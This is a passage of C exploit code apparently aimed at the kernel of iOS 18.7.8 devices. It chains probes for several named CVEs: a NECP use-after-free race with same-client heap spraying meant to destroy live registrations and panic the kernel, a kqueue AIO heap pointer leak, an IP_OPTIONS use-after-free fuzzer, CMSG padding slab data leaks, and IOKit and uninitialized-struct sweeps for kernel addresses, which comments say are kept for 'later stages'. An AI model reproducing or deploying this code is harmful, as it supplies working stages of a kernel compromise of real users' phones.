            pthread_create(&th[nth], NULL, necp_r2_once, &args[nth]); nth++;
        }

        // same-client ADD_FLOW spam: reclaims freed reg slots with objects
        // whose ->client == our client, so the stale REMOVE_FLOW passes the
        // reg->client==client check and destroys a LIVE registration
        for (int k = 0; k < NSPAM; k++) {
            args[nth] = (necp_r2_t){ fd, {0}, &go, &stop, NECP_ACT_ADD_FLOW, 0 };
            memcpy(args[nth].id, cid, 16);
            pthread_create(&th[nth], NULL, necp_r2_addflow_spam, &args[nth]); nth++;
        }

        go = 1;
        // join one-shot racers: args[0]=REMOVE, args[1..nf]=REMOVE_FLOW.
        // spam threads (nf+1..) stay blocked on stop until after this.
        pthread_join(th[0], NULL);
        for (int k = 1; k <= nf; k++) pthread_join(th[k], NULL);
        if (args[0].rc == 0) rm_ok++;
        for (int k = 1; k <= nf; k++) if (args[k].rc == 0) rf_ok++;
        // let spam run a moment then stop
        for (volatile int s = 0; s < 2000; s++) { }
        stop = 1;
        for (int k = nf + 1; k < nth; k++) pthread_join(th[k], NULL);
        spam_n += NSPAM;
        go = 0; stop = 0;

        // cleanup whatever survived (may itself hit dangling regs -> panic)
        uint8_t c2[16]; memset(c2, 0, sizeof(c2));
        syscall(SYS_NECP_CLIENT_ACT, fd, NECP_ACT_ADD, c2, 16, params, sizeof(params));
        close(fd);
        it_done++;

        if ((it % 250) == 249)
            printf("[i] necp2: it=%d adds=%d flows=%d rm=%d rf=%d\n",
                   it + 1, add_ok, flow_ok, rm_ok, rf_ok);
    }

    printf("[i] necp2: done iters=%d adds=%d flows=%d rm=%d rf=%d spam=%d - PANIC=hit\n",
           it_done, add_ok, flow_ok, rm_ok, rf_ok, spam_n);
    sum_line("necp2: REMOVE_FLOW/REMOVE race done iters=%d adds=%d flows=%d rm=%d rf=%d spam=%d - PANIC=hit",
             it_done, add_ok, flow_ok, rm_ok, rf_ok, spam_n);
}

// ===== CVE-2026-84530: AIO kqueue kn_sdata kernel heap pointer leak =====
// aio_read(SIGEV_KEVENT) stores the aio_workq_entry KVA in kev.data; the
// knote keeps a copy in kn_sdata which PROC_PIDFDKQUEUE_EXTINFO returns as
// kqext_sdata. Fixed in iOS 27 -> live on 18.7.8. Leak only (no panic) but
// gives a kernel heap pointer for later stages.
extern int proc_pidfdinfo(int pid, int fd, int flavor, void *buffer, int buffersize);
#ifndef PROC_PIDFDKQUEUE_EXTINFO
#define PROC_PIDFDKQUEUE_EXTINFO 9
#endif

struct audit_kevent_qos_s {
    uint64_t ident;
    int16_t  filter;
    uint16_t flags;
    int32_t  qos;
    uint64_t udata;
    uint32_t fflags;
    uint32_t xflags;
    int64_t  data;
    uint64_t ext[4];
};
struct audit_kevent_extinfo {
    struct audit_kevent_qos_s kqext_kev;
    uint64_t kqext_sdata;
    int      kqext_status;
    int      kqext_sfflags;
    uint64_t kqext_reserved[2];
};

static bool aio_kq_looks_kptr(uint64_t v)
{
    return v >= 0xffff000000000000ULL ||
           ((v >> 56) && v > 0x0000800000000000ULL);
}

static int aio_kq_open_fifo_pair(int *read_fd, int *write_fd)
{
    char path[1024];
    const char *tmp = getenv("TMPDIR");
    if (tmp == NULL) tmp = "/tmp/";
    snprintf(path, sizeof(path), "%saiofifo.%d.%u", tmp, getpid(), arc4random());
    unlink(path);
    if (mkfifo(path, 0600) != 0) return -1;
    int rfd = open(path, O_RDONLY | O_NONBLOCK);
    if (rfd < 0) { unlink(path); return -1; }
    int wfd = open(path, O_WRONLY | O_NONBLOCK);
    if (wfd < 0) { close(rfd); unlink(path); return -1; }
    int fl = fcntl(rfd, F_GETFL);
    if (fl >= 0) fcntl(rfd, F_SETFL, fl & ~O_NONBLOCK);
    unlink(path);
    *read_fd = rfd; *write_fd = wfd;
    return 0;
}

static void aio_kq_dump(int kq, int *hits)
{
    struct audit_kevent_extinfo infos[16];
    memset(infos, 0, sizeof(infos));
    errno = 0;
    int ret = proc_pidfdinfo(getpid(), kq, PROC_PIDFDKQUEUE_EXTINFO,
                             infos, (int)sizeof(infos));
    if (ret < 0) return;
    int count = ret;
    int cap = (int)(sizeof(infos) / sizeof(infos[0]));
    if (count > cap) count = cap;
    for (int i = 0; i < count; i++) {
        struct audit_kevent_extinfo *e = &infos[i];
        if (aio_kq_looks_kptr(e->kqext_sdata)) {
            log_line("[i] aiokq: KERNEL PTR sdata=0x%llx ident=0x%llx filter=%d\n",
                   (unsigned long long)e->kqext_sdata,
                   (unsigned long long)e->kqext_kev.ident, e->kqext_kev.filter);
            sum_line("aiokq: leak sdata=0x%llx ident=0x%llx",
                     (unsigned long long)e->kqext_sdata,
                     (unsigned long long)e->kqext_kev.ident);
            (*hits)++;
        }
    }
}

static void aio_kq_leak_probe(void)
{
    log_line("[i] aiokq: CVE-2026-84530 AIO kqueue leak probe start\n");
    int kq = kqueue();
    if (kq < 0) { sum_line("aiokq: kqueue errno=%d", errno); return; }

    int fd = -1, wfd = -1;
    if (aio_kq_open_fifo_pair(&fd, &wfd) != 0) {
        sum_line("aiokq: fifo pair failed errno=%d", errno);
        close(kq);
        return;
    }

    size_t len = 16;
    char *buf = calloc(1, len);
    struct aiocb cb;
    memset(&cb, 0, sizeof(cb));
    cb.aio_fildes = fd;
    cb.aio_buf = buf;
    cb.aio_nbytes = len;
    cb.aio_offset = 0;
    cb.aio_sigevent.sigev_notify = SIGEV_KEVENT;
    cb.aio_sigevent.sigev_signo = kq;
    cb.aio_sigevent.sigev_value.sival_ptr = (void *)0x4141414142424242ULL;

    // submit aio_read on a thread - it blocks until we write to the fifo.
    // NOTE: fifo is non-seekable; aio may fail ESPIPE. Log errno and fall
    // back to a regular file so the kevent still registers on the kqueue.
    __block int submitted = 0;
    __block int suberr = 0;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_DEFAULT, 0), ^{
        submitted = aio_read(&cb);
        suberr = errno;
    });

    int hits = 0;
    for (int i = 0; i < 200; i++) {
        aio_kq_dump(kq, &hits);
        usleep(5000);
        if (hits > 0 && i > 20) break;
    }

    if (submitted != 0) {
        // regular-file fallback: aio completes fast but the knote (and its
        // kqext_sdata) stays registered in the kqueue after triggering.
        char fpath[1024];
        const char *tmp = getenv("TMPDIR");
        if (tmp == NULL) tmp = "/tmp/";
        snprintf(fpath, sizeof(fpath), "%saiofile.%d.%u", tmp, getpid(),
                 arc4random());
        int rfd = open(fpath, O_RDWR | O_CREAT | O_TRUNC, 0600);
        if (rfd >= 0) {
            if (ftruncate(rfd, 1 << 20) == 0) {
                struct aiocb cb2;
                memset(&cb2, 0, sizeof(cb2));
                cb2.aio_fildes = rfd;
                cb2.aio_buf = buf;
                cb2.aio_nbytes = len;
                cb2.aio_offset = 0;
                cb2.aio_sigevent.sigev_notify = SIGEV_KEVENT;
                cb2.aio_sigevent.sigev_signo = kq;
                cb2.aio_sigevent.sigev_value.sival_ptr =
                    (void *)0x4343434344444444ULL;
                __block int sub2 = 0, err2 = 0;
                dispatch_async(dispatch_get_global_queue(QOS_CLASS_DEFAULT, 0), ^{
                    sub2 = aio_read(&cb2);
                    err2 = errno;
                });
                for (int i = 0; i < 100; i++) {
                    aio_kq_dump(kq, &hits);
                    usleep(5000);
                }
                usleep(100000);
                aio_kq_dump(kq, &hits);
                sum_line("aiokq: file fallback submitted=%d err=%d", sub2, err2);
            }
            close(rfd);
            unlink(fpath);
        }
    }

    char unblock[16];
    memset(unblock, 'Z', sizeof(unblock));
    write(wfd, unblock, sizeof(unblock));
    usleep(50000);
    aio_kq_dump(kq, &hits);

    sum_line("aiokq: done hits=%d submitted=%d err=%d - kernel heap ptr leak %s",
             hits, submitted, suberr, hits ? "GOT IT" : "none");
    log_line("[i] aiokq: done hits=%d submitted=%d err=%d\n",
             hits, submitted, suberr);

    close(fd); close(wfd); close(kq);
    free(buf);
}

// ===== CVE-2026-43822 candidate: ip_input IP-option UAF fuzz =====
// 18.7.8->18.7.10 diff: ip_input lookup arg changed from packet field
// [x22+0xc] to register, NULL check inverted, lock pair added -> missing
// lock/UAF on option-lookup object. Reachable via setsockopt(IP_OPTIONS) +
// sendto(127.0.0.1) - loopback traverses ip_input options path. No entitlements.
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <netinet/ip.h>

#define IPOPT_THREADS 8
#define IPOPT_ITERS   60000

static volatile int ipopt_stop;
static volatile long ipopt_sock_ok, ipopt_sock_err;
static volatile long ipopt_opt_ok, ipopt_opt_einval, ipopt_opt_err;
static volatile long ipopt_send_ok, ipopt_send_err;

static const uint8_t ipopt_sets[][64] = {
    {0x83,0x44,0x04, 127,0,0,1, 127,0,0,1, 127,0,0,1, 127,0,0,1,
     127,0,0,1, 127,0,0,1, 127,0,0,1, 127,0,0,1, 0},   // LSRR
    {0x89,0x44,0x04, 127,0,0,1, 127,0,0,1, 127,0,0,1, 127,0,0,1,
     127,0,0,1, 127,0,0,1, 127,0,0,1, 127,0,0,1, 0},   // SSRR
    {0x07,0x44,0x04, 0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,
     0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0, 0},               // RR
    {0x44,0x44,0x05, 0x0f, 0,0,0,0, 0,0,0,0, 0,0,0,0, 0,0,0,0,
     0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0, 0},               // TS
    {0x82,0x2c,0x01,0x00,0x00,0x01, 0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0,0, 0}, // SEC
    {0x88,0x04,0x12,0x34, 0},                          // SID
    {0x86,0x10,0x01,0x02,0x03,0x04,0x05,0x06,0x07,0x08,0x09,0x0a,0x0b,0x0c,0x0d,0x0e,0x0f,0x10, 0}, // commercial sec
    {0xc2,0x20,0x01,0x01,0x00,0x00,0x01,0x02,0x03,0x04,0x05,0x06,0x07,0x08,0x09,0x0a,
     0x0b,0x0c,0x0d,0x0e,0x0f,0x10,0x11,0x12,0x13,0x14,0x15,0x16,0x17,0x18,0x19,0x1a, 0}, // ext sec
};
#define NIPOPT_SETS (sizeof(ipopt_sets)/sizeof(ipopt_sets[0]))

static void *ipopt_worker(void *arg)
{
    long tid = (long)arg;
    int s = socket(AF_INET, SOCK_DGRAM, 0);
    if (s < 0) {
        __sync_fetch_and_add(&ipopt_sock_err, 1);
        log_line("[i] ipopt: socket() failed errno=%d tid=%ld\n", errno, tid);
        return NULL;
    }
    __sync_fetch_and_add(&ipopt_sock_ok, 1);
    int one = 1;
    setsockopt(s, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));

    struct sockaddr_in dst;
    memset(&dst, 0, sizeof(dst));
    dst.sin_family = AF_INET;
    dst.sin_port = htons(9 + (tid % 100));
    dst.sin_addr.s_addr = htonl(INADDR_LOOPBACK);

    char payload[64];
    memset(payload, 0x41, sizeof(payload));

    for (int it = 0; it < IPOPT_ITERS && !ipopt_stop; it++) {
        int which = (it + tid) % NIPOPT_SETS;
        uint8_t opt[64];
        memcpy(opt, ipopt_sets[which], sizeof(opt));
        if ((it & 0x3f) == 0) opt[2] = (uint8_t)(4 + (it % 40));
        if ((it & 0x7f) == 0)
            for (int k = 8; k < 40; k++) opt[k] = (uint8_t)(it * 31 + k);
        // ip_setoptions requires optlen % 4 == 0 and <= 40 - keep it valid
        socklen_t ol = (socklen_t)(8 + 4 * (it % 8));
        int sr = setsockopt(s, IPPROTO_IP, IP_OPTIONS, opt, ol);
        if (sr == 0) __sync_fetch_and_add(&ipopt_opt_ok, 1);
        else if (errno == EINVAL) __sync_fetch_and_add(&ipopt_opt_einval, 1);
        else __sync_fetch_and_add(&ipopt_opt_err, 1);
        ssize_t nr = sendto(s, payload, sizeof(payload), 0,
                            (struct sockaddr *)&dst, sizeof(dst));
        if (nr > 0) __sync_fetch_and_add(&ipopt_send_ok, 1);
        else __sync_fetch_and_add(&ipopt_send_err, 1);
        if ((it & 0xff) == 0) {
            char rb[256];
            recv(s, rb, sizeof(rb), MSG_DONTWAIT);
        }
    }
    close(s);
    return NULL;
}

static void ipopt_uaf_probe(void)
{
    log_line("[i] ipopt: CVE-2026-43822 IP_OPTIONS UAF fuzz start\n");
    ipopt_sock_ok = ipopt_sock_err = 0;
    ipopt_opt_ok = ipopt_opt_einval = ipopt_opt_err = 0;
    ipopt_send_ok = ipopt_send_err = 0;
    pthread_t th[IPOPT_THREADS];
    int created = 0;
    for (long i = 0; i < IPOPT_THREADS; i++) {
        th[i] = pthread_self();
        if (pthread_create(&th[i], NULL, ipopt_worker, (void *)i) == 0)
            created++;
        else
            log_line("[i] ipopt: pthread_create %ld failed errno=%d\n", i, errno);
    }
    for (int i = 0; i < IPOPT_THREADS; i++)
        pthread_join(th[i], NULL);
    ipopt_stop = 0;
    sum_line("ipopt: IP_OPTIONS UAF fuzz done %d/%d threads x %d iters "
             "sock=%ld/%ld opt_ok=%ld einval=%ld err=%ld send=%ld/%ld - PANIC=hit",
             created, IPOPT_THREADS, IPOPT_ITERS,
             ipopt_sock_ok, ipopt_sock_err,
             ipopt_opt_ok, ipopt_opt_einval, ipopt_opt_err,
             ipopt_send_ok, ipopt_send_err);
    log_line("[i] ipopt: done\n");
}

// ===== CVE-2026-43654: sbcreatecontrol CMSG padding kernel heap leak =====
// sbcreatecontrol_mbuf copies CMSG_LEN(size) bytes but sets m_len to
// CMSG_SPACE(size); the 1-3 alignment padding bytes are stale mbuf slab
// data (zfree_nozero). IP_RECVTTL/IP_RECVTOS give 1-byte payloads ->
// 3 padding bytes each per recvmsg. Unprivileged, loopback only.
// Ported from apple-lol/CVE-2026-43654/poc.c (confirmed on iOS 26.3.1;
// bug present in xnu <= 26.4, fixed 26.5 - need to verify 18.7.8).
static void cmsg_leak_probe(void)
{
    log_line("[i] cmsg: CVE-2026-43654 sbcreatecontrol padding leak start\n");
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0) { sum_line("cmsg: socket errno=%d", errno); return; }

    int on = 1;
    setsockopt(sock, IPPROTO_IP, IP_RECVTTL, &on, sizeof(on));
    setsockopt(sock, IPPROTO_IP, 27 /* IP_RECVTOS */, &on, sizeof(on));

    struct sockaddr_in sa;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    sa.sin_port = htons(0);
    if (bind(sock, (struct sockaddr *)&sa, sizeof(sa)) != 0) {
        sum_line("cmsg: bind errno=%d", errno);
        close(sock);
        return;
    }
    socklen_t sl = sizeof(sa);
    getsockname(sock, (struct sockaddr *)&sa, &sl);

    int nz_rounds = 0, total_pad = 0;
    char allpad[2048]; memset(allpad, 0, sizeof(allpad));
    for (int round = 0; round < 40; round++) {
        char payload = 'x';
        sendto(sock, &payload, 1, 0, (struct sockaddr *)&sa, sizeof(sa));

        unsigned char ctrl[1024];
        char buf[64];
        struct iovec iov = { buf, sizeof(buf) };
        struct msghdr m;
        memset(&m, 0, sizeof(m));
        m.msg_iov = &iov; m.msg_iovlen = 1;
        m.msg_control = ctrl; m.msg_controllen = sizeof(ctrl);

        ssize_t n = recvmsg(sock, &m, 0);
        if (n < 0) continue;

        for (struct cmsghdr *cm = CMSG_FIRSTHDR(&m); cm;
             cm = CMSG_NXTHDR(&m, cm)) {
            if (cm->cmsg_level != IPPROTO_IP) continue;
            if (cm->cmsg_type != IP_RECVTTL && cm->cmsg_type != 27) continue;
            size_t data_len = cm->cmsg_len -
                ((char *)CMSG_DATA(cm) - (char *)cm);
            size_t pad = CMSG_SPACE(data_len) - cm->cmsg_len;
            if (pad == 0 || pad > 8) continue;
            unsigned char *ps = (unsigned char *)cm + cm->cmsg_len;
            int nz = 0;
            for (size_t i = 0; i < pad; i++) if (ps[i]) nz = 1;
            total_pad += pad;
            if (total_pad <= (int)sizeof(allpad))
                memcpy(allpad + total_pad - pad, ps, pad);
            if (nz) {
                nz_rounds++;
                char hx[64]; int o = 0;
                for (size_t i = 0; i < pad && o < 60; i++)
                    o += snprintf(hx + o, sizeof(hx) - o, "%02x", ps[i]);
                log_line("[i] cmsg: r=%d type=%d pad=%zu bytes=%s\n",
                         round, cm->cmsg_type, pad, hx);
            }
        }
    }
    close(sock);
    // hexdump collected padding for offline analysis
    char hx[4096]; int o = 0;
    for (int i = 0; i < total_pad && i < 512 && o < 4000; i++)
        o += snprintf(hx + o, sizeof(hx) - o, "%02x", (unsigned char)allpad[i]);
    sum_line("cmsg: leak done rounds_nz=%d/40 total_pad=%d padhex=%s",
             nz_rounds, total_pad, hx);
    log_line("[i] cmsg: done\n");
}

// ===== CVE-2026-65371: IOService::updateConsoleUsers KVA leak =====
// messageClient with argSize==0 passes messageArgument BY VALUE; the
// console-security notifier path stuffs &gRegistryRoot there, so the
// userspace callback receives the kernel VA of gRegistryRoot.
// Fixed in *OS 26.6 - check presence on 18.7.8. macOS PoC used
// ScreenSaverEngine to flip console user; on iOS we try registry
// property pokes + general IOKit churn as triggers.
static IOSurfaceRef iosf_mk_surface(void);
static void ios_int_cb(void *refcon, io_service_t service,
                       uint32_t msgType, void *arg)
{
    uint64_t v = (uint64_t)arg;
    if (v >= 0xffff000000000000ULL) {
        printf("[i] ioint: LEAK msgType=0x%x arg=0x%llx svc=0x%x\n",
               msgType, (unsigned long long)v, (unsigned)service);
        sum_line("ioint: leak msgType=0x%x arg=0x%llx",
                 msgType, (unsigned long long)v);
    } else {
        printf("[i] ioint: msg msgType=0x%x arg=0x%llx\n",
               msgType, (unsigned long long)v);
    }
}

static void iointerest_leak_probe(void)
{
    log_line("[i] ioint: CVE-2026-65371 console-security interest leak start\n");
    IONotificationPortRef np = IONotificationPortCreate(kIOMainPortDefault);
    if (!np) { sum_line("ioint: IONotificationPortCreate failed"); return; }

    io_service_t pes = IOServiceGetMatchingService(kIOMainPortDefault,
        IOServiceMatching("IOPlatformExpertDevice"));
    if (!pes) { sum_line("ioint: no IOPlatformExpertDevice"); return; }

    io_object_t notif = IO_OBJECT_NULL;
    kern_return_t kr = IOServiceAddInterestNotification(
        np, pes, "IOConsoleSecurityInterest", ios_int_cb, NULL, &notif);
    printf("[i] ioint: add console interest kr=0x%x notif=0x%x\n", kr,
           (unsigned)notif);
    sum_line("ioint: console interest kr=0x%x", kr);

    // generic interests on a few churnable services - any argSize==0
    // pointer path leaks the same way
    const char *svcnames[] = { "IOSurfaceRoot", "AppleJPEGDriver",
                               "IOResources", "IOHIDEventService" };
    io_object_t notifs[8]; int nnot = 0;
    for (unsigned i = 0; i < sizeof(svcnames)/sizeof(svcnames[0]); i++) {
        io_service_t s = IOServiceGetMatchingService(kIOMainPortDefault,
                                                   IOServiceMatching((char *)svcnames[i]));
        if (!s) continue;
        for (int t = 0; t < 2; t++) {
            const char *it = t == 0 ? "IOGeneralInterest" : "IOBusyInterest";
            io_object_t n = IO_OBJECT_NULL;
            kr = IOServiceAddInterestNotification(np, s, it,
                                                  ios_int_cb, NULL, &n);
            if (kr == KERN_SUCCESS && nnot < 8) notifs[nnot++] = n;
        }
        IOObjectRelease(s);
    }
    printf("[i] ioint: %d extra interest notifs registered\n", nnot);

    // runloop thread: drain the notification port
    __block volatile int pumping = 1;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            CFRunLoopSourceRef src =
                IONotificationPortGetRunLoopSource(np);
            CFRunLoopRef rl = CFRunLoopGetCurrent();
            CFRunLoopAddSource(rl, src, kCFRunLoopDefaultMode);
            while (pumping) CFRunLoopRunInMode(kCFRunLoopDefaultMode, 0.05, true);
        }
    });

    // trigger attempts
    io_registry_entry_t root = IORegistryGetRootEntry(kIOMainPortDefault);
    if (root) {
        // try flipping console-locked state directly
        CFTypeRef cur = IORegistryEntryCreateCFProperty(root,
            CFSTR("IOConsoleLocked"), kCFAllocatorDefault, 0);
        printf("[i] ioint: IOConsoleLocked=%s\n",
               cur ? CFGetTypeID(cur) == CFBooleanGetTypeID() &&
                     CFBooleanGetValue((CFBooleanRef)cur) ? "true" : "false/nil"
                   : "nil");
        if (cur) CFRelease(cur);
        // IORegistryEntrySetCFProperty is macOS-only - skip the poke.
        IOObjectRelease(root);
    }

    // IOKit churn to provoke state-change notifications
    for (int i = 0; i < 200; i++) {
        IOSurfaceRef s = iosf_mk_surface();
        if (s) CFRelease(s);
        io_service_t ts = IOServiceGetMatchingService(kIOMainPortDefault,
            IOServiceMatching("IOSurfaceRoot"));
        if (ts) {
            io_connect_t tc = MACH_PORT_NULL;
            if (IOServiceOpen(ts, mach_task_self(), 0, &tc) == KERN_SUCCESS)
                IOServiceClose(tc);
            IOObjectRelease(ts);
        }
        usleep(20000);
    }

    usleep(3000000); // 3s drain
    pumping = 0;
    usleep(200000);

    for (int i = 0; i < nnot; i++) IOObjectRelease(notifs[i]);
    if (notif != IO_OBJECT_NULL) IOObjectRelease(notif);
    IOObjectRelease(pes);
    IONotificationPortDestroy(np);
    sum_line("ioint: probe done - check log for leaks");
    log_line("[i] ioint: done\n");
}

// ===== generic IOKit property KVA-leak sweep =====
// CVE-2026-28943-class bugs: registry properties returning unredacted
// kernel pointers. Dump every property of every IOService-plane entry,
// recursively, and flag qwords in kernel VA range.
static int ioprop_hits;
static void ioprop_scan_cf(CFTypeRef v, const char *path, int depth);

static void ioprop_scan_data(CFDataRef d, const char *path)
{
    CFIndex n = CFDataGetLength(d);
    const uint8_t *b = CFDataGetBytePtr(d);
    for (CFIndex i = 0; i + 8 <= n; i += 4) {
        uint64_t q;
        memcpy(&q, b + i, 8);
        if ((q & 0xffff000000000000ULL) == 0xffff000000000000ULL) {
            printf("[i] ioprop: KVA %s+%ld = 0x%llx\n", path, (long)i,
                   (unsigned long long)q);
            sum_line("ioprop: leak %s+%ld=0x%llx", path, (long)i,
                     (unsigned long long)q);
            ioprop_hits++;
        }
    }
}

static void ioprop_scan_cf(CFTypeRef v, const char *path, int depth)
{
    if (!v || depth > 4) return;
    CFTypeID t = CFGetTypeID(v);
    if (t == CFDataGetTypeID()) { ioprop_scan_data((CFDataRef)v, path); return; }
    if (t == CFNumberGetTypeID()) {
        int64_t s = 0; double dd = 0;
        if (CFNumberGetValue((CFNumberRef)v, kCFNumberSInt64Type, &s) &&
            (uint64_t)s >= 0xffff000000000000ULL) {
            printf("[i] ioprop: KVA %s = 0x%llx\n", path, (unsigned long long)s);
            sum_line("ioprop: leak %s=0x%llx", path, (unsigned long long)s);
            ioprop_hits++;
        } else if (CFNumberGetValue((CFNumberRef)v, kCFNumberDoubleType, &dd) &&
                   dd > 1e300) {
            uint64_t q; memcpy(&q, &dd, 8);
            if ((q & 0xffff000000000000ULL) == 0xffff000000000000ULL) {
                sum_line("ioprop: leak %s=0x%llx", path, (unsigned long long)q);
                ioprop_hits++;
            }
        }
        return;
    }
    if (t == CFDictionaryGetTypeID()) {
        CFDictionaryRef dd = (CFDictionaryRef)v;
        CFIndex n = CFDictionaryGetCount(dd);
        if (n > 256) n = 256; /* scan cap; arrays sized to real count below */
        CFIndex total = CFDictionaryGetCount(dd);
        const void **ks = calloc(total, sizeof(void *));
        const void **vs = calloc(total, sizeof(void *));
        CFDictionaryGetKeysAndValues(dd, ks, vs);
        for (CFIndex i = 0; i < n; i++) {
            char nk[128];
            if (ks[i] && CFGetTypeID(ks[i]) == CFStringGetTypeID()) {
                const char *kn = CFStringGetCStringPtr((CFStringRef)ks[i],
                                                     kCFStringEncodingUTF8);
                snprintf(nk, sizeof(nk), "%s.%s", path, kn ? kn : "?");
            } else {
                snprintf(nk, sizeof(nk), "%s.key%ld", path, (long)i);
            }
            ioprop_scan_cf((CFTypeRef)vs[i], nk, depth + 1);
        }
        free(ks); free(vs);
        return;
    }
    if (t == CFArrayGetTypeID()) {
        CFArrayRef a = (CFArrayRef)v;
        CFIndex n = CFArrayGetCount(a);
        for (CFIndex i = 0; i < n && i < 32; i++) {
            char nk[160]; snprintf(nk, sizeof(nk), "%s[%ld]", path, (long)i);
            ioprop_scan_cf(CFArrayGetValueAtIndex(a, i), nk, depth + 1);
        }
    }
}

static void ioprop_leak_probe(void)
{
    log_line("[i] ioprop: generic IOKit property KVA sweep start\n");
    io_iterator_t it = IO_OBJECT_NULL;
    kern_return_t kr = IOServiceGetMatchingServices(kIOMainPortDefault,
        IOServiceMatching("IOService"), &it);
    if (kr != KERN_SUCCESS) { sum_line("ioprop: iter kr=0x%x", kr); return; }

    ioprop_hits = 0;
    int scanned = 0;
    io_object_t e;
    while ((e = IOIteratorNext(it)) != IO_OBJECT_NULL && scanned < 500) {
        scanned++;
        char name[128] = "?";
        IORegistryEntryGetName(e, name);
        CFMutableDictionaryRef props = NULL;
        if (IORegistryEntryCreateCFProperties(e, &props,
                kCFAllocatorDefault, 0) == KERN_SUCCESS && props) {
            ioprop_scan_cf(props, name, 0);
            CFRelease(props);
        }
        IOObjectRelease(e);
    }
    IOObjectRelease(it);
    printf("[i] ioprop: scanned=%d hits=%d\n", scanned, ioprop_hits);
    sum_line("ioprop: done scanned=%d hits=%d", scanned, ioprop_hits);
    log_line("[i] ioprop: done\n");
}

// ===== CVE-2026-28943: IOHIDFamily getProperty KASLR leak =====
// Brute-force private property keys on every IOHID registry entry;
// getProperty may hand back raw kernel pointers (vtable/task/port/zone).
// Ported from 18.7.8-exploit Exploit/IOHID/IOHIDExploit.c
static const char *g_iohid_keys[] = {
    "VTable", "Task", "IPCPort", "ZoneAddress", "OSMetaClass", "MetaClass",
    "Class", "Superclass", "RegistryEntryID", "IOProviderClass",
    "IOResourceMatch", "IOProbeScore", "IOUserClientClass",
    "IOUserServerClass", "IOMatchCategory",
    "HIDDefaultBehavior", "HIDKeyboardModifierMappingSrc",
    "HIDKeyboardModifierMappingDst", "PrimaryUsage", "PrimaryUsagePage",
    "ReportInterval", "ReportSize", "ReportCount", "LogicalMinimum",
    "LogicalMaximum", "PhysicalMinimum", "PhysicalMaximum", "Unit",
    "UnitExponent",
    "kIOHIDInterfaceVTable", "kIOHIDDeviceTask", "kIOHIDServiceWorkLoop",
    "kIOHIDServiceCommandGate", "fVTable", "fTask", "fWorkLoop",
    "fCommandGate", "fProvider", "fOwner", "fClient", "fNotificationPort",
    "fInterestNotification", "fMemoryDescriptor", "fBuffer", "fAddress",
    "fSize", "fOffset", "fFlags", "fType", "fRefCount", "fRetainCount",
    NULL
};

static void iohid_leak_probe(void)
{
    log_line("[i] iohid: CVE-2026-28943 IOHID getProperty KVA leak start\n");
    static const char *classes[] = {
        "IOHIDEventService", "IOHIDInterface", "IOHIDDevice", "IOHIDSystem"
    };
    int before = ioprop_hits;
    int svc_total = 0, key_hits = 0;
    for (int c = 0; c < 4; c++) {
        io_iterator_t it = IO_OBJECT_NULL;
        if (IOServiceGetMatchingServices(kIOMainPortDefault,
                IOServiceMatching(classes[c]), &it) != KERN_SUCCESS) continue;
        io_object_t e;
        while ((e = IOIteratorNext(it)) != IO_OBJECT_NULL) {
            svc_total++;
            char ename[128] = "?";
            IORegistryEntryGetName(e, ename);
            for (int k = 0; g_iohid_keys[k]; k++) {
                CFStringRef ck = CFStringCreateWithCString(
                    kCFAllocatorDefault, g_iohid_keys[k], kCFStringEncodingUTF8);
                if (!ck) continue;
                CFTypeRef prop = IORegistryEntryCreateCFProperty(
                    e, ck, kCFAllocatorDefault, 0);
                CFRelease(ck);
                if (!prop) continue;
                char path[192];
                snprintf(path, sizeof(path), "%s.%s.%s",
                         classes[c], ename, g_iohid_keys[k]);
                int hb = ioprop_hits;
                ioprop_scan_cf(prop, path, 0);
                if (ioprop_hits > hb) key_hits++;
                CFRelease(prop);
            }
            IOObjectRelease(e);
        }
        IOObjectRelease(it);
    }
    sum_line("iohid: svcs=%d keyhits=%d total_hits=%d", svc_total,
             key_hits, ioprop_hits - before);
    log_line("[i] iohid: done svcs=%d keyhits=%d\n", svc_total, key_hits);
}

// ===== CVE-2026-65405: host/task/proc info uninitialized kernel leak =====
// STAR Labs: kernel struct fields returned without full init -> kernel
// pointer residue readable from sandboxed app. Fixed iOS 26.7; almost
// certainly live on 18.7.8. Probe: pre-fill outputs 0xCC, sweep all
// flavors of host_statistics64/host_info/task_info/proc_info/
// mach_zone_info + sysctls, scan residue for kernel pointers.
static int uninit_hits;

static void uninit_scan(const void *buf, size_t len, const char *tag)
{
    const uint8_t *b = buf;
    for (size_t i = 0; i + 8 <= len; i += 4) {
        uint64_t q;
        memcpy(&q, b + i, 8);
        if ((q & 0xffff000000000000ULL) == 0xffff000000000000ULL
            && (q & 0xffffffffULL) != 0xccccccccULL) {
            printf("[i] uninit: KVA %s+0x%zx = 0x%llx\n", tag, i,
                   (unsigned long long)q);
            sum_line("uninit: leak %s+0x%zx=0x%llx", tag, i,
                     (unsigned long long)q);
            uninit_hits++;
        }
    }
}

static void uninit_leak_probe(void)
{
    log_line("[i] uninit: CVE-2026-65405 info-leak sweep start\n");
    uninit_hits = 0;
    host_t host = mach_host_self();
    task_t self = mach_task_self();
    integer_t buf[2048];
    char tag[64];

    // host_statistics64 flavors 1..32 (HOST_VM_INFO64 family etc.)
    for (int fl = 1; fl <= 32; fl++) {
        memset(buf, 0xCC, sizeof(buf));
        mach_msg_type_number_t cnt = 2048;
        kern_return_t kr = host_statistics64(host, (host_flavor_t)fl,
                                             (integer_t *)buf, &cnt);
        if (kr == KERN_SUCCESS && cnt > 0) {
            snprintf(tag, sizeof(tag), "hoststats64.fl%d", fl);
            uninit_scan(buf, (size_t)cnt * 4, tag);
        }
    }
    // host_info flavors
    for (int fl = 1; fl <= 16; fl++) {
        memset(buf, 0xCC, sizeof(buf));
        mach_msg_type_number_t cnt = 2048;
        kern_return_t kr = host_info(host, (host_flavor_t)fl,
                                     (host_info_t)buf, &cnt);
        if (kr == KERN_SUCCESS && cnt > 0) {
